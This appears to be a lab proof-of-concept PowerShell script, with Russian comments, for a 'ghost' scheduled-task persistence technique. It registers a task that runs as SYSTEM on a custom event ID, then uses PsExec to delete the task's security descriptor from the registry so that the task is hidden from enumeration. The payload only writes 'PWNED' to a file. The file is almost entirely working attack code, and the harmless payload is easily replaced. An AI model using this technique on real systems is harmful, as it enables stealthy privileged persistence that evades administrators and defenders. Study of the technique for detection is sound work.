# scripts/step1-attack.ps1
$ErrorActionPreference = "SilentlyContinue"
$PsExecPath = "C:\Sysinternals\PsExec64.exe"
$TaskName   = "GhostProbe_Event"
$EventSrc   = "GhostTest"
$EventID    = 777

# 1. Подготовка Event Log (Создаем источник, чтобы иметь право писать в него)
if (! [System.Diagnostics.EventLog]::SourceExists($EventSrc)) {
    New-EventLog -LogName Application -Source $EventSrc
    Write-Host "[SETUP] Event Source '$EventSrc' created."
}

# 2. Очистка старого
schtasks /delete /tn $TaskName /f > $null 2>&1

# 3. Генерация XML задачи (Universal способ для Win7 -> Win2025)
# Триггер: Событие в Application, Source=GhostTest, EventID=777
$TaskXML = @"
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Author>Vagrant</Author>
  </RegistrationInfo>
  <Triggers>
    <EventTrigger>
      <Enabled>true</Enabled>
      <Subscription>&lt;QueryList&gt;&lt;Query Id="0" Path="Application"&gt;&lt;Select Path="Application"&gt;*[System[Provider[@Name='$EventSrc'] and EventID=$EventID]]&lt;/Select&gt;&lt;/Query&gt;&lt;/QueryList&gt;</Subscription>
    </EventTrigger>
  </Triggers>
  <Principals>
    <Principal id="Author">
      <UserId>S-1-5-18</UserId> <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>true</AllowHardTerminate>
    <StartWhenAvailable>true</StartWhenAvailable>
    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
    <IdleSettings>
      <StopOnIdleEnd>true</StopOnIdleEnd>
      <RestartOnIdle>false</RestartOnIdle>
    </IdleSettings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>false</Hidden>
    <RunOnlyIfIdle>false</RunOnlyIfIdle>
    <WakeToRun>false</WakeToRun>
    <ExecutionTimeLimit>PT1H</ExecutionTimeLimit>
    <Priority>7</Priority>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>cmd.exe</Command>
      <Arguments>/c echo PWNED > C:\pwned.txt</Arguments>
    </Exec>
  </Actions>
</Task>
"@

$XmlPath = "C:\Windows\Temp\task.xml"
$TaskXML | Out-File $XmlPath -Encoding Unicode

# 4. Импорт задачи
schtasks /create /tn $TaskName /xml $XmlPath /f > $null
if ($LASTEXITCODE -ne 0) {
    Write-Host "[ERROR] Failed to create base task."
    exit 1
}
Write-Host "[SETUP] Task created via XML."

# 5. GHOSTING: Удаление SD из реестра через PsExec
# HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\GhostProbe_Event
$RegKey = "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\$TaskName"
Write-Host "[ATTACK] Removing Security Descriptor (SD)..."

Start-Process -FilePath $PsExecPath `
    -ArgumentList "-accepteula -s -d reg delete `"$RegKey`" /v SD /f" `
    -Wait -WindowStyle Hidden

Write-Host "[ATTACK] Done. Ready for Reboot."